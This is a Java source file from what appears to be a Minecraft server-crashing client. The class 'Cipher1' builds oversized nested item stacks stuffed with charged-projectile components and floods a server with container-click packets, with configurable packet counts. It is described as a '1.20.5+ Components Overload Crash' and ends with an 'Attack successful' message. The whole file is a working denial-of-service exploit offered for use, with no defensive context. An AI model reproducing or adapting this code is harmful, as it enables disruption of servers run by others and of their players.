package us.whitedev.crashers.impl;

import de.florianmichael.vialoadingbase.ViaLoadingBase;
import it.unimi.dsi.fastutil.ints.Int2ObjectArrayMap;
import java.util.ArrayList;
import java.util.List;
import us.whitedev.crashers.Crasher;
import us.whitedev.gui.clickgui.ClickGui;
import us.whitedev.protocol.components.data.DataComponents;
import us.whitedev.protocol.components.data.impl.DataChargedProjectiles;
import us.whitedev.protocol.components.objects.ItemStack;
import us.whitedev.protocol.packets.PacketCodec;
import us.whitedev.protocol.packets.play.PacketContainerClick;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

public class Cipher1
implements Crasher {
    private static final String METHOD_NAME = "Cipher1";
    private boolean enabled = false;

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        int chargedProjectilesCount1 = Integer.parseInt(args[3]);
        int chargedProjectilesCount2 = Integer.parseInt(args[4]);
        this.setEnabled(true);
        msgHelper.sendMessage("Starting crashing with &f" + (ClickGui.IS_VISIBLE ? this.getName() : "******"), true);
        int protocol = ViaLoadingBase.getInstance().getTargetVersion().getVersion();
        if (protocol >= 768 && protocol < 770) {
            ArrayList<ItemStack> chargedProjectiles = new ArrayList<ItemStack>(chargedProjectilesCount1);
            ItemStack chargedProjectile = new ItemStack(1, 1, null);
            for (int i = 0; i < chargedProjectilesCount1; ++i) {
                chargedProjectiles.add(chargedProjectile);
            }
            DataComponents components = new DataComponents();
            components.put(new DataChargedProjectiles(chargedProjectiles));
            ItemStack stack1 = new ItemStack(1233, 1, components);
            ArrayList<ItemStack> chargedProjectiles2 = new ArrayList<ItemStack>(chargedProjectilesCount2);
            for (int i = 0; i < chargedProjectilesCount2; ++i) {
                chargedProjectiles2.add(stack1);
            }
            components = new DataComponents();
            components.put(new DataChargedProjectiles(chargedProjectiles2));
            ItemStack stack2 = new ItemStack(1233, 1, components);
            PacketCodec.sendPacket(new PacketContainerClick(protocol, 0, 1, 10, PacketContainerClick.ContainerActionType.CLICK_ITEM, PacketContainerClick.ContainerAction.RIGHT_CLICK, stack2, new Int2ObjectArrayMap<ItemStack>()), packets);
        } else {
            msgHelper.sendMessage("To use " + this.getName() + " you must be using &cVersion 1.21.2/1.21.4&7, and your current protocol is &c" + protocol, true);
        }
        this.setEnabled(false);
        msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
    }

    @Override
    public String getName() {
        return METHOD_NAME;
    }

    @Override
    public boolean getEnabled() {
        return this.enabled;
    }

    @Override
    public void setEnabled(boolean bool) {
        this.enabled = bool;
    }

    @Override
    public String getArgsUsage() {
        return "packets[100], size[2048], count[11]";
    }

    @Override
    public List<OptionUtil> getOptions() {
        return List.of(new OptionUtil("Packets", OptionType.INTEGER), new OptionUtil("Size", OptionType.INTEGER), new OptionUtil("Count", OptionType.INTEGER));
    }

    @Override
    public String getDescription() {
        return "1.20.5+ Components Overload Crash";
    }
}
